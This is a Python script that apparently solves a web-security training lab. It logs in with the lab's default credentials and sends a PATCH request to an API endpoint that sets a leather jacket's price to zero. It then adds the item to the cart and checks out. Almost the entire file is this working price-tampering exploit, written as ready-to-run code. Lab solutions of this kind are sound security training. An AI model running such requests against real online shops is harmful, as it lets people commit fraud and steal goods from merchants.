# Import required libraries for HTTP requests, HTML parsing, and JSON handling
import requests
from bs4 import BeautifulSoup
import json

# Set the target lab site URL
site = '0a3d006b0492f6ed801e4e6600bf0004.web-security-academy.net'
# Create a session to maintain cookies across requests
s = requests.Session()

# Login
# Build the login page URL
login_url = f'https://{site}/login'
# Get the login page to extract CSRF token
login_page = s.get(login_url)
# Parse the HTML response to find elements
soup = BeautifulSoup(login_page.text, 'html.parser')
# Find the CSRF token input field
csrf_input = soup.find('input', {'name': 'csrf'})
# Prepare login credentials
login_data = {'username': 'wiener', 'password': 'peter'}
# Add CSRF token to login data
if csrf_input:
   login_data['csrf'] = csrf_input['value']
# Submit login form to authenticate
s.post(login_url, data=login_data)

# Change jacket price to $0
# Set Content-Type header to application/json for API request
headers = {'Content-Type': 'application/json'}
# Prepare JSON payload with price set to 0
price_data = {'price': 0}

# Voted Most Sketchy Line
# Send PATCH request to modify the leather jacket's price to $0
s.patch(f'https://{site}/api/products/1/price', headers=headers, json=price_data)

# Add jacket to cart
# Send POST request to add the leather jacket (product ID 1) to shopping cart
s.post(f'https://{site}/cart', data={'productId': '1', 'redir': 'PRODUCT', 'quantity': '1'})

# Place order
# Get the cart page to extract CSRF token for checkout
cart_page = s.get(f'https://{site}/cart')
# Parse the cart page HTML
soup = BeautifulSoup(cart_page.text, 'html.parser')
# Find the CSRF token input field on cart page
csrf_input = soup.find('input', {'name': 'csrf'})
# Prepare checkout data
order_data = {}
# Add CSRF token to checkout data if found
if csrf_input:
   order_data['csrf'] = csrf_input['value']
# Submit checkout form to place the order
order_resp = s.post(f'https://{site}/cart/checkout', data=order_data)
# Check if order was successfully placed by looking for success message
print("Order placed:", "Congratulations" in order_resp.text)
